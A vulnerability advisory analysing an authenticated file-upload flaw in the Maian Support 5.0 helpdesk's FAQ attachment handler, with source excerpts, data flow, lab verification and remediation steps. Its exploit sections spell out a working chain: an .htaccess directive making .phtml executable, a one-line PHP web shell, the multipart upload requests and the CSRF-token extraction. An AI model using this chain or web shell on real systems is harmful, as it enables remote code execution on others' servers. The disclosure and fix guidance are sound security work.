# Maian Support 5.0 - Authenticated Unrestricted FAQ Attachment Upload via addAttachments() Leading to PHP Code Execution

## 1. Overview

Maian Support 5.0 is a self-hosted helpdesk application published by Maian Script World. The distribution
is readable PHP: the deployed tree contains the classes that implement the application's features, and
the handler examined in this advisory is a function whose entire decision surface can be read by opening
`admin/control/classes/class.faq.php`. There is no packed binary and no obfuscated bytecode container in
the portion of the tree the record works with, so the phrase "source identification" in this document
means what it says and the reading can be reproduced by anyone holding the same distribution.

The application is administered through a single PHP front controller at `/admin/index.php`. The
parameter `p` selects a page and the parameter `ajax` selects an AJAX operation. Session state is carried
in the application's session, and the application additionally requires a per-request anti-CSRF token
that it prints into each admin page as a meta tag and expects back in an `X-CSRF-TOKEN` request header.
The feature set behind that gate is the ordinary one for a helpdesk product: support tickets, FAQ
entries, and attachments. The FAQ attachment feature is the subject of this advisory.

The research record works against a conventional LAMP-shaped deployment. Its Docker composition has two
containers: a web container built on `php:8.2-apache-bookworm` and a database container built on
`mysql:8.0`. The web service is published on loopback at `127.0.0.1:8089`, mapped to port 80 inside the
container, and the application tree is installed at `/var/www/maian/public`. The loopback publication and
the credential chosen for the run are laboratory containment decisions; they are called out again in
Section 9 and in the CVSS discussion, and they should not be read as claims about how a third-party
deployment is exposed.

The defect sits in the FAQ attachment handler. `addAttachments()` accepts the uploaded parts, applies one
name transformation, and moves the result into `content/attachments-faq/`, a directory under the web
root. The transformation is not an extension allowlist. It rewrites `.php` to `.phps` and replaces three
characters, which leaves `.phtml` and `.htaccess` intact; the destination directory, as recorded, has no
execution guard of its own and the server honours `.htaccess` overrides. The combination means an
authenticated administrator can upload an Apache directive file and a PHP script into a web-served
directory and then request the script. The recorded run executed commands as `www-data` (`uid=33`).

The rest of this document is organised as follows. Section 2 states the finding in summary form. Sections
3 through 7 establish the chain from the authentication boundary through the attack surface to the sink,
the source and the data flow between them. Section 8 reconstructs the exploit from the recorded run,
Section 9 reproduces the recorded dynamic evidence and states exactly what that evidence covers and what
it does not, Section 10 argues reachability and impact, Section 11 gives the remediation, and Section 12
records the CWE mapping and the identifier status.

## 2. Vulnerability Summary

The defect in one sentence: the authenticated FAQ attachment handler stores a client-supplied part under
`content/attachments-faq/` after a filename transformation that is not an extension allowlist, so an
administrator session can place an Apache directive file and a PHP script in a web-served directory and
run commands with the web server's identity.

The record classifies the defect as CWE-434, unrestricted upload of a file with a dangerous type. The
application's contribution to the chain is the missing extension control, the insufficient name
transformation, and the absence of an execution guard or an override restriction on the destination
directory. The command execution that follows is performed by the uploaded PHP script itself, which the
record shows as `<?php system($_GET['c']); ?>`; there is no command-injection sink anywhere in the
application's own code that the attacker reaches directly.

Three properties make this a finding rather than an intended capability:

- The handler is reachable by an administrator, but the stored artifact is served by the web server to
  whoever requests its URL. The privilege required to create the artifact and the privilege required to
  use it are not the same thing.
- The uploaded filenames pass through `mswCleanFile()`, a helper that replaces `.php` with `.phps` and
  strips three characters. That is a renamed-extension defence for one extension, not a type control. A
  part named `.phtml` and a part named `.htaccess` both pass it unchanged.
- The destination directory sits inside the document root, is served by the same Apache instance, and,
  per the record, carries no `.htaccess` of its own and runs under `AllowOverride All`. A file the
  attacker places there can therefore not only be served, it can change how the server treats the
  directory.

The record also notes the product's own inconsistency. The ticket attachment path is shown calling a
`type()` helper (recorded at `class.tickets.php:78`) that the record identifies as an extension
allowlist, while the FAQ handler applies none. The defence exists in the code base, is applied on one
upload path, and is absent from the one this finding lives on.

Prerequisites, stated narrowly: a valid administrator credential for the installation (the record states
there is no product default administrator), network reachability to the admin panel, the ability to
complete the CSRF handshake that any legitimate administrator completes, and, for the `.phtml` payload,
a server that honours `.htaccess` in the attachment directory as the recorded deployment does. No second
vulnerability is required, no race is required, and no configuration weakness beyond the product's own
code is required.

## 3. Authentication Boundary

The boundary is real, and the advisory's severity depends on stating it correctly. The record describes
three mechanisms on the admin panel:

- An administrator session. The panel lives at `/admin/`, and the record identifies the authentication
  class as Authenticated: an administrator session on the application's admin panel. The administrator
  accounts are stored in the `help_users` table, where the panel's users carry `admin=yes`, and the
  credential is set by the installer rather than shipped as a product default. The record states plainly
  that there is no default administrator account.
- A per-request anti-CSRF token. The admin pages render the token in a meta tag,
  `<meta name="x-header-csrf" content="...">` (recorded at `admin/content/header.php:10`), and
  state-changing requests return it in the `X-CSRF-TOKEN` header, which the record describes as compared
  against the session's `csrf_token`. The research script extracts the token from the login page and
  reads a refreshed token from the dashboard before uploading.
- A login path that the record records as `mswSQL` backed with `bcrypt` password hashing and the CSRF
  gate, with no default-credential fallback. The record finds no login bypass.

The authentication class for this advisory is therefore Authenticated: an administrator session on the
application's admin panel, and the chain consumes that session as a legitimate administrator would. The
CSRF token is not an obstacle: the credential holder obtains it from the application's own pages and
submits it through the application's own AJAX route. Nothing in the chain forges a session, reuses a
token across sessions, or defeats the check.

No lower-privilege account tier with access to the FAQ attachment action appears in the record. That
absence is what fixes the CVSS privilege metric at High, and the calculation is shown in Section 10 and
in the summary rather than asserted from convention. The record also records a separate admin-cookie SQL
injection lead whose exploitation requires the application's `SECRET_KEY`; the record describes that
secret as not obtainable without authentication and does not treat the lead as a route to the admin
session. It is not part of this chain.

What the boundary does not do is constrain the artifact. Once the upload succeeds, the script is served
from the web root at a stable URL, and the record's trigger request is a plain GET to that URL. The
record does not record a session or token check on the trigger request; the URL is a file under
`content/`, not an admin route, and the request in the recorded chain is issued as an ordinary GET. This
advisory states that as the record states it and does not claim an authentication bypass on the trigger.

## 4. Attack Surface

The attack surface of this finding is one route, one operation and one directory.

The route is `/admin/index.php`, and the operation is selected by `ajax=faqattach`. The FAQ editor posts
a multipart body to that route carrying the uploaded parts in the `file[]` field and the companion
`process=1` field. Before the request reaches the handler, the session and the `X-CSRF-TOKEN` header must
be present, exactly as for any other administrative action.

The handler is `addAttachments()` in `admin/control/classes/class.faq.php`, with the file-write
construction recorded at `admin/control/classes/class.faq.php:226`. The dispatch is direct: the record
shows the `ajax=faqattach` case invoking `addAttachments()` once the session and token gates have passed,
with no additional capability check, content-type gate or extension gate between the route and the
function.

The destination is `content/attachments-faq/`. In the recorded deployment the application tree lives at
`/var/www/maian/public`, so the directory is `/var/www/maian/public/content/attachments-faq/` inside the
web container. The record reports that directory as mode `drwxrwxrwx`, carrying no `.htaccess` of its
own, under an Apache configuration with `AllowOverride All`. These three facts are what let an
attacker-supplied `.htaccess` take effect in the directory. The record's exploitation chain depends on
that server configuration, and this advisory states the dependency rather than presenting the chain as
configuration-independent.

The contrast with the ticket path is the last piece of surface context. The record notes that the ticket
upload handler calls a `type()` extension validation (recorded at `class.tickets.php:78`), while the FAQ
handler does not. The application therefore knows how to validate the extension on an attachment upload;
the FAQ handler simply does not do it.

## 5. Sink Identification

The file-write sink is inside `addAttachments()`, recorded at `admin/control/classes/class.faq.php:226`.
Its two branches and the storage destination are described by the record as follows:

```php
// admin/control/classes/class.faq.php:226 addAttachments()
if ($FAQ->renamefaq == 'no') {
    $new = mswCleanFile($f_name);
    // replaces .php with .phps and the characters &, ', # with _
} else {
    $new = $ID.'.'.$ext;
    // keeps the original extension
}
// moveFile to content/attachments-faq/$new
```

The record's reading of the flow has three decisions that carry the finding. The FAQ path does not call
`type()` even though the ticket path does. The `renamefaq=no` branch calls `mswCleanFile()`, which is a
narrow rewrite rather than a reject list. And the destination is inside the web root, in a directory the
record reports as world-writable, without an `.htaccess` of its own, under `AllowOverride All`.

The helper that performs the rewrite, recorded in `control/functions.php`, is:

```php
// control/functions.php mswCleanFile($file)
return preg_replace("/[&'#]/", "_", str_replace('.php', '.phps', $file));
```

Read it in two steps. The inner `str_replace('.php', '.phps', $file)` replaces the substring `.php`
wherever it occurs. The outer `preg_replace` then replaces any `&`, `'` or `#` byte with `_` and leaves
everything else untouched. The consequence for the exploit is direct: the name `.htaccess` contains none
of `.php`, `&`, `'` or `#`, so it passes unchanged; the name `shell.phtml` does not contain the substring
`.php` (it contains `.phtml`, which the replacement does not match), and it contains none of the three
characters, so it also passes unchanged. The two files the recorded exploit uploads are therefore exactly
the files that land on disk.

The other `renamefaq` branch replaces the transformation with `$ID.'.'.$ext`. The record notes that this
branch preserves the original extension, that a stored `.php` file would remain executable under it, and
that the chain is therefore exploitable under either setting of the flag. The verified run used the
`renamefaq=no` branch, because the deployment's `help_settings` row read back as `no`. The record's
statement about the other branch is reported here as the record gives it and was not exercised in the
recorded run.

The recorded destination listing confirms the landing of the authenticated upload rather than a
hypothetical write: the container-side listing of
`/var/www/maian/public/content/attachments-faq/` shows both `.htaccess` and `shell.phtml` present and
owned by `www-data`. That is the sink's whole story - no path traversal, no filename injection into a
shell, no memory corruption; the handler writes the attacker's chosen bytes under the attacker's chosen
name into a directory the web server will serve.

## 6. Source Identification

The source is the multipart field `file[]`, posted with `process=1` to
`/admin/index.php?ajax=faqattach` by an authenticated administrator holding a valid `X-CSRF-TOKEN`. The
handler reads the uploaded part's client-supplied filename from the multipart `Content-Disposition`
header and uses it, after the transformation described in Section 5, as the destination filename. The
client-supplied name is fully attacker-controlled: it is the `filename=` parameter on the part, and the
record does not describe any layer between the browser and the handler that rewrites it.

The complete pre-sink path recorded for `addAttachments()` is:

```
$_FILES['file']['name'][i]                                  # attacker-controlled filename
  -> mswCleanFile($f_name)                                  # control/functions.php
  -> $new                                                   # .php -> .phps, & ' # -> _
  -> moveFile to content/attachments-faq/$new               # admin/control/classes/class.faq.php:226
  -> GET /content/attachments-faq/<name>                    # web reachable, executed
```

Two observations about this source. First, the only validation between the request and the sink is
`mswCleanFile()`, so that helper is the whole of the product's input handling for this parameter on the
`renamefaq=no` branch; there is no second stage to catch what it lets through. Second, the multipart
structure means the attacker does not need to smuggle anything past a content-type expectation: the part
can be sent as `application/octet-stream` and the handler does not inspect the declared type. The only
gates on the source are the administrator session, the CSRF token, and the handler's own filename
handling.

## 7. Data Flow

The end-to-end path recorded in the research is six requests, and the transformation of the two payload
names happens to be the identity function on this branch. The flow is:

```
[administrator]
  GET /admin/index.php?p=login
    -> session cookie + x-header-csrf meta token
  POST /admin/index.php?ajax=login (user, pass, X-CSRF-TOKEN)
    -> {"msg":"ok"} administrator session

[upload .htaccess]
  POST /admin/index.php?ajax=faqattach (process=1, X-CSRF-TOKEN, file[]=.htaccess)
    -> ajax case 'faqattach' -> addAttachments()
    -> renamefaq=no -> mswCleanFile('.htaccess') = '.htaccess'
    -> content/attachments-faq/.htaccess

[upload shell.phtml]
  POST /admin/index.php?ajax=faqattach (process=1, X-CSRF-TOKEN, file[]=shell.phtml)
    -> mswCleanFile('shell.phtml') = 'shell.phtml'
    -> content/attachments-faq/shell.phtml

[trigger]
  GET /content/attachments-faq/shell.phtml?c=id
    -> .htaccess: AddType application/x-httpd-php .phtml
    -> system($_GET['c']) -> uid=33(www-data)
```

Three properties of the flow are worth naming. The taint never crosses a memory-safety boundary: it is
plain request data carried from the multipart body to a filename, from the filename to a path under the
web root, and then to the web server on a later request. The second request that matters is not part of
the upload at all: it is the ordinary HTTP request for the stored script, and the server's handling of
`.phtml` in that directory is determined by the `.htaccess` the first upload placed there. And the two
uploaded files remain on disk, so the flow can be re-entered at the trigger step without repeating the
authentication or the uploads, which is what the record means when it calls the shell persistent.

The data flow continues after the trigger. The stored script runs under the web server's identity and
`system($_GET['c'])` hands the query parameter to the configured shell. The recorded run used that
parameter to read the server's identity (`id`), to write a marker file under `/tmp`, to read the marker
back, and to print the kernel string with `uname -a`. Those are the measured effects; the advisory does
not add effects that the record did not observe.

## 8. Exploit Construction

The exploit is short because the application does the work. Its recorded steps, in order:

1. Fetch `/admin/index.php?p=login` and extract the anti-CSRF token from the `x-header-csrf` meta tag,
   keeping the session cookie the response sets.
2. Authenticate with `POST /admin/index.php?ajax=login`, sending `user` and `pass` in the body and the
   token in the `X-CSRF-TOKEN` header. Success is the JSON body containing `{"msg":"ok"}`.
3. Fetch `/admin/index.php` with the authenticated session. The record's script re-reads the token from
   the dashboard's meta tag.
4. Post the multipart body to `/admin/index.php?ajax=faqattach`: `process=1` and a `file[]` part named
   `.htaccess` whose body is the Apache directive.
5. Post the same multipart shape with a `file[]` part named `shell.phtml` whose body is the PHP script.
6. Request `/content/attachments-faq/shell.phtml?c=<command>` and read the command output from the
   response body.

The two payload files are the smallest thing that proves execution. The `.htaccess` file contains one
directive:

```
AddType application/x-httpd-php .phtml
```

It instructs Apache to treat `.phtml` files in the directory as PHP. The `shell.phtml` file contains the
one-line script the record used:

```
<?php system($_GET['c']); ?>
```

The multipart request that carries each file, reconstructed from the record's client, has the ordinary
shape:

```
--<boundary>
Content-Disposition: form-data; name="process"

1
--<boundary>
Content-Disposition: form-data; name="file[]"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .phtml
--<boundary>--
```

The CSRF token is extracted with the regular expression
`<meta\s+name="x-header-csrf"\s+content="([^"]+)"`, applied to the login page and again to the
dashboard. The record's client builds the multipart body by hand from the standard library, with a
generated boundary, and sends the token in the `X-CSRF-TOKEN` header.

Three construction choices deserve comment. The uploaded `.htaccess` is named exactly `.htaccess` because
that is the name the web server looks for; the helper's rewrite does not touch it. The uploaded script is
`.phtml` rather than `.php` because the `.php` substring is the one the helper rewrites; the record's
authors chose the extension that the server can still be told to execute through the directive file.
And the directory's own lack of an `.htaccess`, together with the recorded `AllowOverride All`, is what
the first upload depends on. The record also notes that the deployment's `renamefaq` setting was
confirmed by reading `SELECT renamefaq FROM help_settings` and finding `no`; under the other setting the
extension is preserved and the record states the chain remains exploitable.

The proof of concept shipped with this advisory is
`exploit/maian_support_faq_upload_poc.py`. It is a standard-library client: `argparse` for the target,
port, administrator credentials, marker path and timeout; `--target` defaults to `192.0.2.10` and
`--port` defaults to `80`; it keeps a cookie jar across the six steps. It uploads the same two recorded
payload files and then issues only marker traffic: a command that writes a fresh marker token into a file
under `/tmp`, and a second command that reads the same file back. It does not delete, reconfigure or
persist anything beyond the two uploaded files (which it must, to prove the chain) and the marker. Its
default action is non-destructive, and the operator supplies the administrator credential explicitly.

## 9. Dynamic Verification

Verification was dynamic and end to end against the self-hosted instance described in Section 1. The
recorded environment was a Docker composition with a web container built on `php:8.2-apache-bookworm`
serving the application from `/var/www/maian/public` and a database container built on `mysql:8.0`; the
web service was published on loopback at `127.0.0.1:8089` mapped to port 80. The administrator credential
was created for that deployment by the researcher. No vendor hardware, no vendor-hosted service and no
third-party installation was involved.

The recorded stdout of the run, quoted from the exploitation record and stopping at the end of the
command-output block, is:

```
[*] Step 1: GET /admin/index.php?p=login (seed session + CSRF token)
[*]   HTTP 200, token extracted from x-header-csrf
[*] Step 2: POST /admin/index.php?ajax=login (admin auth)
[*]   HTTP 200, response: {"msg":"ok",...}
[*] Step 3: GET /admin/index.php (dashboard, confirm session)
[*]   HTTP 200, token refreshed
[*] Step 4: Upload .htaccess (AddType application/x-httpd-php .phtml)
[*]   HTTP 200, response: {"msg":"ok",...}
[*] Step 5: Upload shell.phtml (<?php system($_GET['c']); ?>)
[*]   HTTP 200, response: {"msg":"ok",...}
[*] Step 6: GET /content/attachments-faq/shell.phtml?c=id
[*]   HTTP 200
[*]   Response body:
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Step 1 returned the login page and the CSRF token; step 2 returned `{"msg":"ok"}` for the administrator
login; steps 4 and 5 each returned `{"msg":"ok"}` for their upload; and step 6 returned HTTP 200 with the
identity of the web process. That exchange establishes both halves of the claim: the file was accepted
and stored (the upload completed with an ok response) and the stored file was executed by the server
under the uploaded name (the trigger returned the command's output rather than the script's source or a
404).

The record did not stop at the echoed output. It wrote a marker file and read the marker back from inside
the web container rather than from the HTTP channel:

```
$ docker exec maian-web cat /tmp/<marker file>
<recorded marker token>
```

The marker value read inside the container matched the value written by the command, and the file existed
in the container's filesystem where only a process running inside that container could have created it.
The exact marker filename and marker token recorded in the run are not reproduced in this package; the
read-back itself is reported as the record gives it. A `uname -a`
request returned a Linux container kernel on x86_64, and the container-side listing of
`/var/www/maian/public/content/attachments-faq/` showed both uploaded files present and owned by
`www-data`. The record also states that the uploaded shell persists on disk and can be triggered by a
later GET without repeating the upload.

The boundary of this evidence must be stated as plainly as the evidence itself. It is a single
self-hosted Docker instance assembled from the product distribution, running on one host, driven over
loopback, in a composition under the researcher's control. One run is recorded. The administrator
credential was chosen for that deployment and is not a product default. No vendor statement was
obtained. No third-party installation, customer deployment or vendor-hosted service was touched. The
particular Apache setting and directory permissions that the chain relies on - `AllowOverride All`, no
`.htaccess` in the directory, mode `drwxrwxrwx` - were recorded for this deployment; the claim this
advisory makes is bounded to a deployment with that shape, and the summary and the affected-products
section repeat the condition rather than smoothing it over. The command ceiling measured in the record is
`www-data` (`uid=33`); escalation to root, container escape and persistence beyond the web-root directory
were not tested and are not claimed. No identifier has been assigned to this 5.0 variant; the record
names CVE-2020-37091 only for the earlier v4.3 issue.

## 10. Reachability and Security Impact

Reachability facts, each taken from the record:

- Authenticated reachability is direct. Once the administrator session exists, the route
  `/admin/index.php?ajax=faqattach` dispatches to `addAttachments()` with no additional filter. The
  administrator does not need a special role, plugin or configuration switch beyond the recorded
  `.htaccess`-capable deployment.
- The uploaded artifact is web-reachable. The `.htaccess` and the `.phtml` script are stored in
  `/var/www/maian/public/content/attachments-faq/` inside the document root, and the recorded trigger is a
  plain GET to `/content/attachments-faq/shell.phtml?c=<command>`. The record does not describe a session
  or token requirement on that request.
- The chain is plain HTTP request and response in both directions. It does not depend on a
  man-in-the-middle, a local service, a cache, or a deployment quirk beyond the recorded Apache
  configuration.
- The trigger is a file under the web root, so the access it buys is not bounded by the session that
  created it. The record states that the uploaded shell persists on disk and can be triggered later
  without re-running the upload.

The impact follows from the identity the code runs as. The record measures `www-data` (`uid=33`,
`gid=33`), the Apache worker account. An attacker with that identity can read the application tree,
including the configuration that holds the database credentials the application uses, and can read and
write the support data the application manages. The product is a helpdesk: its FAQ content and support
records are the data it exists to hold, and the application's own files are what define its behaviour.
Confidentiality, integrity and availability are all High for that reason: the primitive is arbitrary code
execution inside the component that holds the data.

Persistence is the part most often overstated in upload findings, so state it precisely. The two uploaded
files remain on disk and remain reachable at stable URLs until an operator removes them, so the access
outlives the session that created it - that is straightforwardly true of files in a document root.
Whether that survives a container rebuild depends on whether the application tree is on a volume, which
is a property of the deployment and was not tested. No escalation to root, no container escape and no
host-level persistence is claimed, and none is needed for the impact above.

The record also records a separate admin-cookie SQL-injection lead whose exploitation requires the
application's `SECRET_KEY`, described there as not obtainable without authentication. That lead is not
part of this chain, does not provide an unauthenticated path to the admin session, and does not change
the authentication class of this finding. The authentication class remains Authenticated: an
administrator session on the application's admin panel.

## 11. Fix Recommendations

The remediation has a correct order: close the execution path first, because it is cheap and complete,
then fix the validation, because it is the root cause, then cover the other branch and add the
regression test, because a partial patch is misleading.

1. Apply an extension allowlist in the FAQ handler. The record's first recommendation is to call the
   existing `type()` validation from `addAttachments()`, matching the ticket attachment path recorded at
   `class.tickets.php:78`, so that a part whose final extension is not on the allowlist is refused before
   the write.
2. Strengthen `mswCleanFile()`. The record recommends blocking `.htaccess`, `.phtml`, `.phar` and the
   other dangerous extensions, not only rewriting `.php` to `.phps`. A `.php`-only rewrite is a rename
   for one extension, not a type control.
3. Deny execution in `content/attachments-faq/`. The record recommends an `.htaccess` in that directory
   carrying both `php_flag engine off` and `Require all denied`, which removes the ability to execute
   anything uploaded there regardless of its name.
4. Restrict `.htaccess` overrides for the attachment directories: set `AllowOverride None` for them in the
   Apache configuration, so a file dropped by an upload cannot redefine the server's handling of the
   directory.
5. Move attachment storage out of the document root. Store uploaded files outside the web root and serve
   them through a download script that authenticates the requester and sets an appropriate
   `Content-Disposition` header, so stored bytes are never handed to an interpreter.
6. Fix the `renamefaq=yes` branch as well. The record notes that it preserves the original extension and
   remains exploitable; a patch that covers only the `mswCleanFile()` branch leaves that setting open.
7. Add a regression test at the handler level: upload a part with a `.phtml` extension as an
   administrator and assert either a rejection or a stored file that cannot execute, and repeat with
   `.php` and `.htaccess`; run the same test against every handler in the product that reaches a
   filesystem write.
8. Until a patch exists, operators should restrict the admin panel to trusted networks, avoid credential
   reuse, and audit `content/attachments-faq/` for unexpected `.htaccess`, `.phtml` and `.php` files.
   Because the vulnerable action is ordinary administration, a policy that only alerts on "suspicious"
   uploads will not fire; a filename-and-extension rule on that directory will.

The record's five recommendations are the first five items above, in the same order; the last three items
apply the same review to the other branch and to the operator's side of the problem and are stated as
such rather than as new findings.

## 12. CWE

CWE-434, unrestricted upload of a file with a dangerous type, is the mapping the record gives and the one
that describes the application's own defect: the handler accepts a file whose type it never constrains,
and stores it where that type becomes executable. Every element of the chain - the missing `type()`
allowlist, the `.php`-only rewrite, the `.phtml` extension that survives it, the `.htaccess` directive
that makes the extension executable, and the web-served destination directory - is an instance of that
class.

The command execution that follows is performed by the uploaded script, whose body the record shows as
`<?php system($_GET['c']); ?>`. That is the consequence the class predicts, not a separate class
assignment in the record: the record maps this finding to CWE-434, and this advisory preserves that
mapping rather than inventing a second one. Reporting the finding as a shell-injection issue alone would
misdirect the fix toward the script's contents, which the attacker controls and which do not exist in the
product's code; the product's contribution is the upload path and the missing execution guard.

No identifier has been assigned to this 5.0 variant. The only CVE identifier the record names is
CVE-2020-37091, which the record attaches to the FAQ attachment issue in the v4.3 line and describes as
the earlier issue this finding is a variant of; it is not asserted here as an identifier for 5.0.

---

Written by the 0day Rubbish Research Team.
